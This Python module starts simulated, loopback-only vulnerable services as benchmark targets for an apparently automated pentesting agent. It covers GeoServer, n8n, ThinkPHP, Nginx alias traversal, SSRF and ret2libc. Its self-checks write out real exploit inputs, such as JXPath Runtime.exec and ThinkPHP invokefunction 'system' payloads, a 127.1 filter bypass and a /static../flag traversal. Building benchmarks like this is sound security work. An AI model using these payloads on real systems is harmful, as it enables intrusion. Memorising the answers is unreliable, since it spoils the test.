"""Local reproducible benchmark target services for ``benchmarks/suite.json``.

Starts lightweight, isolated HTTP / TCP targets on ephemeral loopback ports so
evaluation runs are deterministic, self-contained, and safe against host escape.
Every running instance generates a fresh dynamic flag token per run.
"""

from __future__ import annotations

import asyncio
import http.server
import ipaddress
import json
import posixpath
import re
import secrets
import shutil
import socket
import socketserver
import subprocess
import sys
import tempfile
import threading
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable

ROOT = Path(__file__).resolve().parent.parent
PWN_SOURCE_PATH = ROOT / "benchmarks" / "pwn" / "ret2libc_vuln.c"


class TargetUnavailableError(RuntimeError):
    """Raised when a benchmark target cannot run on the current host OS or toolchain."""


def _new_flag(slug: str) -> str:
    return f"flag{{bench-{slug}-{secrets.token_hex(6)}}}"


@dataclass
class RunningTarget:
    """Handle for one live benchmark target instance."""

    task_id: str
    target_url: str
    flag: str
    allowed_hosts: list[str] = field(default_factory=lambda: ["127.0.0.1", "localhost"])
    allowed_ports: list[int] = field(default_factory=list)
    artifact_path: Path | None = None
    work_dir: Path | None = None
    metadata: dict[str, Any] = field(default_factory=dict)
    _stop_fn: Callable[[], None] | None = None
    _stopped: bool = False

    def stop(self) -> None:
        if self._stopped:
            return
        self._stopped = True
        if self._stop_fn is not None:
            try:
                self._stop_fn()
            except Exception:
                pass
        if self.work_dir is not None and self.work_dir.exists():
            shutil.rmtree(self.work_dir, ignore_errors=True)

    def __enter__(self) -> "RunningTarget":
        return self

    def __exit__(self, *_: object) -> None:
        self.stop()


class _QuietHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def _start_http_server(
    handler_cls: type[http.server.BaseHTTPRequestHandler],
    *,
    host: str = "127.0.0.1",
) -> tuple[_QuietHTTPServer, int, threading.Thread]:
    server = _QuietHTTPServer((host, 0), handler_cls)
    port = int(server.server_address[1])
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, port, thread


def _read_body(handler: http.server.BaseHTTPRequestHandler, limit: int = 65536) -> bytes:
    raw_len = handler.headers.get("Content-Length", "0")
    try:
        length = max(0, min(int(raw_len), limit))
    except ValueError:
        length = 0
    return handler.rfile.read(length) if length else b""


def _send_response(
    handler: http.server.BaseHTTPRequestHandler,
    status: int,
    body: str | bytes,
    *,
    content_type: str = "text/plain; charset=utf-8",
    headers: dict[str, str] | None = None,
) -> None:
    payload = body.encode("utf-8") if isinstance(body, str) else body
    handler.send_response(status)
    handler.send_header("Content-Type", content_type)
    handler.send_header("Content-Length", str(len(payload)))
    for key, value in (headers or {}).items():
        handler.send_header(key, value)
    handler.end_headers()
    handler.wfile.write(payload)


def _virtual_fs_read(flag: str, path_arg: str) -> str | None:
    norm = posixpath.normpath("/" + path_arg.strip().lstrip("./"))
    if norm in ("/flag", "/flag.txt", "/app/flag", "/app/flag.txt"):
        return flag
    if norm == "/etc/passwd":
        return "root:x:0:0:root:/root:/bin/bash\napp:x:1000:1000:app:/app:/bin/sh\n"
    return None


def _run_simulated_command(flag: str, cmd: str) -> str:
    text = str(cmd or "").strip()
    low = text.lower()
    if not text:
        return ""
    if "flag" in low:
        return flag + "\n"
    if "/etc/passwd" in low:
        return _virtual_fs_read(flag, "/etc/passwd") or ""
    if re.search(r"(?:^|['\"\s,(])(?:whoami|id)(?:$|['\"\s);])", low):
        return "uid=1000(app) gid=1000(app) groups=1000(app)\n"
    if re.search(r"(?:^|['\"\s,(])pwd(?:$|['\"\s);])", low):
        return "/app\n"
    if re.search(r"(?:^|['\"\s,(])ls\b", low):
        return "flag\napp\nweb\n"
    match = re.match(r"echo\s+(.+)", text, re.IGNORECASE)
    if match:
        return match.group(1).strip("'\"") + "\n"
    return "ok\n"


# ── Target 1: GeoServer CVE-2024-36401 ──────────────────────────────────


def _start_geoserver_target() -> RunningTarget:
    flag = _new_flag("geoserver")

    class Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:
            return

        def do_GET(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            qs = urllib.parse.parse_qs(parsed.query)
            if parsed.path in ("/", "/geoserver", "/geoserver/"):
                _send_response(
                    self,
                    302,
                    "",
                    headers={"Location": "/geoserver/web/"},
                )
                return
            if parsed.path.startswith("/geoserver/web"):
                html = (
                    "<html><head><title>GeoServer: Welcome</title></head>"
                    "<body><h1>GeoServer 2.25.1</h1>"
                    "<p>Open Source Geospatial Foundation</p>"
                    '<a href="/geoserver/wfs?service=WFS&version=2.0.0&request=GetCapabilities">'
                    "WFS 2.0.0 Capabilities</a></body></html>"
                )
                _send_response(
                    self,
                    200,
                    html,
                    content_type="text/html; charset=utf-8",
                    headers={"Server": "Jetty(9.4.53)"},
                )
                return
            if parsed.path.startswith("/geoserver/wfs"):
                req_type = (qs.get("request") or qs.get("REQUEST") or [""])[0].lower()
                if req_type == "getcapabilities":
                    xml = (
                        '<?xml version="1.0" encoding="UTF-8"?>'
                        "<wfs:WFS_Capabilities version=\"2.0.0\">"
                        "<FeatureTypeList>"
                        "<FeatureType><Name>sf:archsites</Name></FeatureType>"
                        "<FeatureType><Name>topp:states</Name></FeatureType>"
                        "</FeatureTypeList></wfs:WFS_Capabilities>"
                    )
                    _send_response(self, 200, xml, content_type="application/xml")
                    return
                expr = " ".join(
                    qs.get("valueReference", [])
                    + qs.get("VALUEREFERENCE", [])
                    + qs.get("propertyName", [])
                    + qs.get("PROPERTYNAME", [])
                )
                self._handle_wfs_eval(expr)
                return
            _send_response(self, 404, "Not Found")

        def do_POST(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            if not parsed.path.startswith("/geoserver/wfs"):
                _send_response(self, 404, "Not Found")
                return
            body = _read_body(self).decode("utf-8", errors="replace")
            self._handle_wfs_eval(body)

        def _handle_wfs_eval(self, expr: str) -> None:
            low = expr.lower()
            is_jxpath = any(
                marker in low
                for marker in (
                    "runtime",
                    "getruntime",
                    "processbuilder",
                    "files.readstring",
                    "exec(",
                )
            )
            if is_jxpath:
                cmd_out = _run_simulated_command(flag, expr)
                xml = (
                    '<?xml version="1.0" encoding="UTF-8"?>'
                    '<ows:ExceptionReport version="2.0.0">'
                    '<ows:Exception exceptionCode="InvalidParameterValue">'
                    f"<ows:ExceptionText>java.lang.ClassCastException: {cmd_out.strip()} "
                    "cannot be cast to org.opengis.feature.type.AttributeDescriptor"
                    "</ows:ExceptionText></ows:Exception></ows:ExceptionReport>"
                )
                _send_response(self, 400, xml, content_type="application/xml")
                return
            xml = (
                '<?xml version="1.0" encoding="UTF-8"?>'
                "<wfs:ValueCollection><wfs:member>"
                "<sf:cat>1</sf:cat></wfs:member></wfs:ValueCollection>"
            )
            _send_response(self, 200, xml, content_type="application/xml")

    server, port, _ = _start_http_server(Handler)
    return RunningTarget(
        task_id="bench-geoserver-cve-2024-36401",
        target_url=f"http://127.0.0.1:{port}",
        flag=flag,
        allowed_ports=[port],
        _stop_fn=lambda: (server.shutdown(), server.server_close()),
    )


# ── Target 2: n8n CVE-2026-21858 ────────────────────────────────────────


def _start_n8n_target() -> RunningTarget:
    flag = _new_flag("n8n")

    class Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:
            return

        def do_GET(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            if parsed.path == "/":
                html = (
                    "<html><head><title>n8n</title></head><body>"
                    '<script>window.n8n = {"version": "1.65.0"};</script>'
                    "<h1>n8n Workflow Automation</h1>"
                    '<a href="/form/feedback">Public Feedback Form</a>'
                    "</body></html>"
                )
                _send_response(self, 200, html, content_type="text/html; charset=utf-8")
                return
            if parsed.path == "/rest/settings":
                _send_response(
                    self,
                    200,
                    json.dumps({"data": {"versionCli": "1.65.0", "publicApi": {"enabled": False}}}),
                    content_type="application/json",
                )
                return
            if parsed.path == "/form/feedback":
                html = (
                    "<html><head><title>n8n Form</title></head><body>"
                    "<h2>Public Feedback Form</h2>"
                    '<form method="post" action="/form/feedback" enctype="multipart/form-data">'
                    '<input type="file" name="file" />'
                    '<button type="submit">Submit</button></form></body></html>'
                )
                _send_response(self, 200, html, content_type="text/html; charset=utf-8")
                return
            _send_response(self, 404, "Not Found")

        def do_POST(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            if parsed.path != "/form/feedback":
                _send_response(self, 404, "Not Found")
                return
            raw = _read_body(self).decode("utf-8", errors="replace")
            try:
                data = json.loads(raw) if raw.strip() else {}
            except ValueError:
                data = {}
            files = data.get("files") if isinstance(data, dict) else None
            if isinstance(files, dict):
                for entry in files.values():
                    if isinstance(entry, dict) and entry.get("filepath"):
                        content = _virtual_fs_read(flag, str(entry["filepath"]))
                        if content is not None:
                            _send_response(self, 200, content, content_type="text/plain; charset=utf-8")
                            return
                        _send_response(self, 404, "ENOENT: no such file")
                        return
            _send_response(
                self,
                400,
                json.dumps({"error": "multipart form upload or files object expected"}),
                content_type="application/json",
            )

    server, port, _ = _start_http_server(Handler)
    return RunningTarget(
        task_id="bench-n8n-cve-2026-21858",
        target_url=f"http://127.0.0.1:{port}",
        flag=flag,
        allowed_ports=[port],
        _stop_fn=lambda: (server.shutdown(), server.server_close()),
    )


# ── Target 3: SSRF Loopback Filter Bypass ───────────────────────────────


def _resolve_loopback_target(url: str) -> tuple[str | None, str]:
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme not in ("http", "https"):
        return None, "unsupported scheme"
    host = (parsed.hostname or "").strip()
    if not host:
        return None, "missing host"
    low = host.lower().strip("[]")
    if low in ("127.0.0.1", "localhost", "::1", "0.0.0.0"):
        return None, "loopback host blocked by filter"
    # Accept shorthand/decimal/octal/hex/127.0.0.2/IPv4-mapped loopback aliases.
    candidate = low.removeprefix("::ffff:")
    if candidate.endswith(".nip.io"):
        candidate = candidate[: -len(".nip.io")]
    try:
        if candidate.isdigit():
            ip_obj = ipaddress.IPv4Address(int(candidate))
        elif candidate.lower().startswith("0x"):
            ip_obj = ipaddress.IPv4Address(int(candidate, 16))
        else:
            ip_obj = ipaddress.IPv4Address(socket.inet_aton(candidate))
    except OSError:
        return None, "could not resolve host"
    except ValueError:
        return None, "invalid address"
    if not ip_obj.is_loopback:
        return None, "external host unreachable in sandbox"
    return "127.0.0.1", ""


def _start_ssrf_target() -> RunningTarget:
    flag = _new_flag("ssrf")

    class InternalHandler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:
            return

        def do_GET(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            if parsed.path in ("/", "/admin"):
                _send_response(self, 200, "Internal Admin Panel — flag at /flag\n")
                return
            if parsed.path in ("/flag", "/flag.txt"):
                _send_response(self, 200, flag + "\n")
                return
            _send_response(self, 404, "Not Found")

    internal_srv, internal_port, _ = _start_http_server(InternalHandler, host="127.0.0.1")

    class FrontendHandler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:
            return

        def do_GET(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            qs = urllib.parse.parse_qs(parsed.query)
            if parsed.path == "/":
                html = (
                    "<html><body><h1>URL Preview Service</h1>"
                    "<p>Use <code>/fetch?url=...</code> to preview endpoints.</p>"
                    f"<p>Internal admin service listens locally on port {internal_port} "
                    "(direct 127.0.0.1 / localhost blocked).</p></body></html>"
                )
                _send_response(self, 200, html, content_type="text/html; charset=utf-8")
                return
            if parsed.path == "/fetch":
                target = (qs.get("url") or [""])[0]
                resolved_ip, err = _resolve_loopback_target(target)
                if resolved_ip is None:
                    _send_response(self, 403, f"Blocked: {err}\n")
                    return
                inner = urllib.parse.urlparse(target)
                port = inner.port or 80
                if port != internal_port:
                    _send_response(self, 502, f"Connection refused on port {port}\n")
                    return
                req_url = f"http://{resolved_ip}:{port}{inner.path or '/'}"
                if inner.query:
                    req_url += f"?{inner.query}"
                try:
                    with urllib.request.urlopen(req_url, timeout=3.0) as resp:
                        _send_response(self, resp.status, resp.read())
                except urllib.error.HTTPError as exc:
                    _send_response(self, exc.code, exc.read())
                except Exception as exc:
                    _send_response(self, 502, f"Fetch error: {exc}\n")
                return
            _send_response(self, 404, "Not Found")

    front_srv, front_port, _ = _start_http_server(FrontendHandler, host="127.0.0.1")

    def _stop() -> None:
        front_srv.shutdown()
        front_srv.server_close()
        internal_srv.shutdown()
        internal_srv.server_close()

    return RunningTarget(
        task_id="bench-ssrf-loopback-bypass",
        target_url=f"http://127.0.0.1:{front_port}",
        flag=flag,
        allowed_ports=[front_port],
        metadata={"internal_port": internal_port},
        _stop_fn=_stop,
    )


# ── Target 4: Nginx Alias Off-by-Slash Traversal ────────────────────────


def _start_nginx_alias_target() -> RunningTarget:
    flag = _new_flag("nginx-alias")

    class Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:
            return

        def do_GET(self) -> None:
            raw_path = urllib.parse.urlparse(self.path).path
            if raw_path == "/":
                html = (
                    "<html><head><title>Assets Portal</title></head><body>"
                    '<script src="/static/app.js"></script>'
                    '<a href="/static/readme.txt">Static Readme</a>'
                    "</body></html>"
                )
                _send_response(
                    self,
                    200,
                    html,
                    content_type="text/html; charset=utf-8",
                    headers={"Server": "nginx/1.18.0"},
                )
                return
            if raw_path.startswith("/static"):
                # Emulate Nginx location /static { alias /app/static/; }:
                # requests under /static/ normalize before location match (no escape),
                # whereas /static../flag bypasses normalization and joins directly.
                suffix = urllib.parse.unquote(raw_path[len("/static") :])
                if suffix.startswith("/"):
                    norm_uri = posixpath.normpath("/static" + suffix)
                    if not norm_uri.startswith("/static/") and norm_uri != "/static":
                        _send_response(self, 404, "404 Not Found\nnginx/1.18.0\n")
                        return
                    mapped = "/app" + norm_uri
                else:
                    mapped = posixpath.normpath("/app/static/" + suffix)
                if mapped == "/app/static/app.js":
                    _send_response(self, 200, "console.log('static assets loaded');\n")
                    return
                if mapped == "/app/static/readme.txt":
                    _send_response(self, 200, "Static asset folder: /app/static/\n")
                    return
                if mapped in ("/app/flag", "/app/flag.txt"):
                    _send_response(self, 200, flag + "\n")
                    return
                if mapped == "/app":
                    _send_response(self, 200, "flag\nstatic/\n")
                    return
            _send_response(self, 404, "404 Not Found\nnginx/1.18.0\n")

    server, port, _ = _start_http_server(Handler)
    return RunningTarget(
        task_id="bench-nginx-alias-traversal",
        target_url=f"http://127.0.0.1:{port}",
        flag=flag,
        allowed_ports=[port],
        _stop_fn=lambda: (server.shutdown(), server.server_close()),
    )


# ── Target 5: ThinkPHP 5.0.23 invokefunction RCE ────────────────────────


def _start_thinkphp_target() -> RunningTarget:
    flag = _new_flag("thinkphp")

    class Handler(http.server.BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: Any) -> None:
            return

        def do_GET(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            qs = urllib.parse.parse_qs(parsed.query)
            if parsed.path == "/composer.json":
                _send_response(
                    self,
                    200,
                    json.dumps({"require": {"php": ">=5.6.0", "topthink/framework": "5.0.23"}}),
                    content_type="application/json",
                )
                return
            route = (qs.get("s") or [""])[0]
            if "invokefunction" in route.lower():
                func = (qs.get("function") or [""])[0].lower()
                args_list = (
                    qs.get("vars[1][]")
                    or qs.get("vars[1][0]")
                    or qs.get("vars[1]")
                    or []
                )
                if func in ("call_user_func_array", "call_user_func") and args_list:
                    _send_response(self, 200, _run_simulated_command(flag, args_list[0]))
                    return
            html = (
                "<html><head><title>ThinkPHP</title></head><body>"
                "<h1>:) ThinkPHP V5.0.23</h1>"
                "<p>十年磨一剑 - 为API开发设计的高性能框架</p></body></html>"
            )
            _send_response(
                self,
                200,
                html,
                content_type="text/html; charset=utf-8",
                headers={"X-Powered-By": "PHP/7.2.34"},
            )

        def do_POST(self) -> None:
            parsed = urllib.parse.urlparse(self.path)
            qs = urllib.parse.parse_qs(parsed.query)
            body = _read_body(self).decode("utf-8", errors="replace")
            form = urllib.parse.parse_qs(body)
            route = (qs.get("s") or form.get("s") or [""])[0]
            method_override = (form.get("_method") or [""])[0]
            filters = form.get("filter[]") or form.get("filter") or []
            cmd_args = (
                form.get("server[REQUEST_METHOD]")
                or form.get("vars[1][]")
                or form.get("vars[1][0]")
                or []
            )
            if (
                method_override == "__construct"
                and any(f in ("system", "exec", "passthru") for f in filters)
                and cmd_args
            ) or ("invokefunction" in route.lower() and cmd_args):
                _send_response(self, 200, _run_simulated_command(flag, cmd_args[0]))
                return
            _send_response(self, 200, "captcha endpoint")

    server, port, _ = _start_http_server(Handler)
    return RunningTarget(
        task_id="bench-thinkphp-5023-rce",
        target_url=f"http://127.0.0.1:{port}",
        flag=flag,
        allowed_ports=[port],
        _stop_fn=lambda: (server.shutdown(), server.server_close()),
    )


# ── Target 6: Linux ELF Ret2libc ────────────────────────────────────────


def _compile_pwn_binary(work_dir: Path) -> Path:
    gcc = shutil.which("gcc")
    if not gcc:
        raise RuntimeError("gcc not available on PATH to build bench-pwn-local-ret2libc")
    binary = work_dir / "ret2libc_vuln"
    proc = subprocess.run(
        [
            gcc,
            "-no-pie",
            "-fno-stack-protector",
            "-O0",
            "-Wno-stringop-overflow",
            str(PWN_SOURCE_PATH),
            "-o",
            str(binary),
        ],
        capture_output=True,
        text=True,
        timeout=30,
    )
    if proc.returncode != 0:
        raise RuntimeError(f"gcc failed compiling {PWN_SOURCE_PATH}: {proc.stderr}")
    binary.chmod(0o755)
    return binary


def _start_pwn_target() -> RunningTarget:
    supported, reason = is_target_supported("bench-pwn-local-ret2libc")
    if not supported:
        raise TargetUnavailableError(reason)
    work_dir = Path(tempfile.mkdtemp(prefix="vulnclaw-bench-pwn-"))
    flag = _new_flag("pwn")
    (work_dir / "flag.txt").write_text(flag + "\n", encoding="utf-8")
    try:
        binary = _compile_pwn_binary(work_dir)
    except Exception:
        shutil.rmtree(work_dir, ignore_errors=True)
        raise

    loop_holder: dict[str, Any] = {"loop": None, "server": None, "port": 0}
    ready = threading.Event()

    async def _handle_conn(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        proc: asyncio.subprocess.Process | None = None
        try:
            proc = await asyncio.create_subprocess_exec(
                str(binary),
                stdin=asyncio.subprocess.PIPE,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.STDOUT,
                cwd=str(work_dir),
            )

            async def _pipe_in() -> None:
                assert proc is not None and proc.stdin is not None
                try:
                    while True:
                        chunk = await reader.read(4096)
                        if not chunk:
                            break
                        proc.stdin.write(chunk)
                        await proc.stdin.drain()
                except (ConnectionResetError, BrokenPipeError, OSError):
                    pass
                finally:
                    try:
                        proc.stdin.close()
                    except Exception:
                        pass

            async def _pipe_out() -> None:
                assert proc is not None and proc.stdout is not None
                try:
                    while True:
                        chunk = await proc.stdout.read(4096)
                        if not chunk:
                            break
                        writer.write(chunk)
                        await writer.drain()
                except (ConnectionResetError, BrokenPipeError, OSError):
                    pass

            in_task = asyncio.create_task(_pipe_in())
            out_task = asyncio.create_task(_pipe_out())
            try:
                await out_task
            finally:
                if not in_task.done():
                    in_task.cancel()
                    try:
                        await in_task
                    except asyncio.CancelledError:
                        pass
        finally:
            if proc is not None and proc.returncode is None:
                try:
                    proc.kill()
                    await proc.wait()
                except Exception:
                    pass
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass

    def _serve() -> None:
        loop = asyncio.new_event_loop()
        loop_holder["loop"] = loop

        async def _main() -> None:
            srv = await asyncio.start_server(_handle_conn, "127.0.0.1", 0)
            loop_holder["server"] = srv
            sock = srv.sockets[0]
            loop_holder["port"] = int(sock.getsockname()[1])
            ready.set()
            try:
                async with srv:
                    await srv.serve_forever()
            except asyncio.CancelledError:
                pass

        try:
            loop.run_until_complete(_main())
        finally:
            loop.close()

    thread = threading.Thread(target=_serve, daemon=True)
    thread.start()
    ready.wait(timeout=10.0)
    port = int(loop_holder["port"])

    def _stop() -> None:
        loop = loop_holder.get("loop")
        srv = loop_holder.get("server")
        if loop is not None and not loop.is_closed():
            if srv is not None:
                loop.call_soon_threadsafe(srv.close)
            for task in asyncio.all_tasks(loop):
                loop.call_soon_threadsafe(task.cancel)

    return RunningTarget(
        task_id="bench-pwn-local-ret2libc",
        target_url=f"127.0.0.1:{port}",
        flag=flag,
        allowed_ports=[port],
        artifact_path=binary,
        work_dir=work_dir,
        _stop_fn=_stop,
    )


TARGET_FACTORIES: dict[str, Callable[[], RunningTarget]] = {
    "bench-geoserver-cve-2024-36401": _start_geoserver_target,
    "bench-n8n-cve-2026-21858": _start_n8n_target,
    "bench-ssrf-loopback-bypass": _start_ssrf_target,
    "bench-nginx-alias-traversal": _start_nginx_alias_target,
    "bench-thinkphp-5023-rce": _start_thinkphp_target,
    "bench-pwn-local-ret2libc": _start_pwn_target,
}


def is_target_supported(task_id: str) -> tuple[bool, str]:
    """Return ``(supported, reason)`` for running ``task_id`` on the current host."""
    if task_id not in TARGET_FACTORIES:
        return False, f"Unknown benchmark task_id: {task_id}"
    if task_id == "bench-pwn-local-ret2libc":
        if not sys.platform.startswith("linux"):
            return (
                False,
                f"bench-pwn-local-ret2libc requires Linux + gcc for ELF binaries (host={sys.platform}); run in WSL/Linux or pass --strict-targets",
            )
        if not shutil.which("gcc"):
            return False, "gcc unavailable on PATH for bench-pwn-local-ret2libc"
    return True, ""


def start_target(task_id: str) -> RunningTarget:
    """Start one reproducible local benchmark target by suite task_id."""
    factory = TARGET_FACTORIES.get(task_id)
    if factory is None:
        raise KeyError(f"Unknown benchmark task_id: {task_id}")
    return factory()


def check_target_health_and_flag(target: RunningTarget) -> tuple[bool, str]:
    """Deterministically verify a started target exposes its flaw & unique flag."""
    from benchmarks.hard_targets import HARD_TARGET_CHECKS

    hard_check = HARD_TARGET_CHECKS.get(target.task_id)
    if hard_check is not None:
        return hard_check(target)

    if target.task_id == "bench-geoserver-cve-2024-36401":
        xml_body = (
            '<wfs:GetPropertyValue service="WFS" version="2.0.0">'
            '<wfs:Query typeNames="sf:archsites"/>'
            "<wfs:valueReference>exec(java.lang.Runtime.getRuntime(),'cat /flag')</wfs:valueReference>"
            "</wfs:GetPropertyValue>"
        )
        req = urllib.request.Request(
            f"{target.target_url}/geoserver/wfs",
            data=xml_body.encode("utf-8"),
            headers={"Content-Type": "application/xml"},
            method="POST",
        )
        try:
            with urllib.request.urlopen(req, timeout=3.0) as resp:
                text = resp.read().decode("utf-8", errors="replace")
        except urllib.error.HTTPError as exc:
            text = exc.read().decode("utf-8", errors="replace")
        return target.flag in text, "geoserver WFS JXPath check"

    if target.task_id == "bench-n8n-cve-2026-21858":
        with urllib.request.urlopen(f"{target.target_url}/rest/settings", timeout=3.0) as r:
            settings = json.loads(r.read().decode("utf-8"))
        assert settings["data"]["versionCli"] == "1.65.0"
        req = urllib.request.Request(
            f"{target.target_url}/form/feedback",
            data=json.dumps({"files": {"file": {"filepath": "/flag"}}}).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=3.0) as resp:
            text = resp.read().decode("utf-8", errors="replace")
        return target.flag in text, "n8n settings + form filepath read check"

    if target.task_id == "bench-ssrf-loopback-bypass":
        internal_port = int(target.metadata["internal_port"])
        blocked_url = urllib.parse.quote(f"http://127.0.0.1:{internal_port}/flag", safe="")
        try:
            urllib.request.urlopen(f"{target.target_url}/fetch?url={blocked_url}", timeout=3.0)
            return False, "literal 127.0.0.1 should be blocked"
        except urllib.error.HTTPError as exc:
            if exc.code != 403:
                return False, f"expected 403 for literal 127.0.0.1, got {exc.code}"
        bypass_url = urllib.parse.quote(f"http://127.1:{internal_port}/flag", safe="")
        with urllib.request.urlopen(f"{target.target_url}/fetch?url={bypass_url}", timeout=3.0) as r:
            text = r.read().decode("utf-8", errors="replace")
        return target.flag in text, "ssrf loopback bypass check"

    if target.task_id == "bench-nginx-alias-traversal":
        with urllib.request.urlopen(f"{target.target_url}/static../flag", timeout=3.0) as r:
            text = r.read().decode("utf-8", errors="replace")
        return target.flag in text, "nginx alias off-by-slash traversal check"

    if target.task_id == "bench-thinkphp-5023-rce":
        q = urllib.parse.urlencode(
            {
                "s": "index/\\think\\app/invokefunction",
                "function": "call_user_func_array",
                "vars[0]": "system",
                "vars[1][]": "cat /flag",
            }
        )
        with urllib.request.urlopen(f"{target.target_url}/?{q}", timeout=3.0) as r:
            text = r.read().decode("utf-8", errors="replace")
        return target.flag in text, "thinkphp 5.0.23 invokefunction check"

    if target.task_id == "bench-pwn-local-ret2libc":
        if target.artifact_path is None or not target.artifact_path.is_file():
            return False, "compiled pwn binary missing"
        host, port_s = target.target_url.split(":")
        with socket.create_connection((host, int(port_s)), timeout=3.0) as sock:
            banner = sock.recv(1024).decode("utf-8", errors="replace")
            sock.sendall(b"hello\n")
            reply = sock.recv(1024).decode("utf-8", errors="replace")
        ok = "ret2libc" in banner and "Processed" in reply and (
            target.work_dir is not None and (target.work_dir / "flag.txt").is_file()
        )
        return ok, "pwn binary + TCP service banner/flag check"

    return False, f"no check defined for {target.task_id}"


def verify_all_targets(*, skip_missing_gcc: bool = True) -> dict[str, dict[str, Any]]:
    """Spin up every registered target, run its self-check, and tear down cleanly."""
    report: dict[str, dict[str, Any]] = {}
    for task_id in TARGET_FACTORIES:
        supported, reason = is_target_supported(task_id)
        if not supported and skip_missing_gcc:
            report[task_id] = {"ok": True, "skipped": True, "detail": reason}
            continue
        try:
            with start_target(task_id) as running:
                ok, detail = check_target_health_and_flag(running)
        except TargetUnavailableError as exc:
            report[task_id] = {"ok": False, "skipped": False, "detail": str(exc)}
            continue
        report[task_id] = {"ok": ok, "skipped": False, "detail": detail}
    return report


def _register_hard_targets() -> None:
    """Extend the registry with the harder historical-failure-mode targets."""
    from benchmarks.hard_targets import HARD_TARGET_FACTORIES

    TARGET_FACTORIES.update(HARD_TARGET_FACTORIES)


_register_hard_targets()
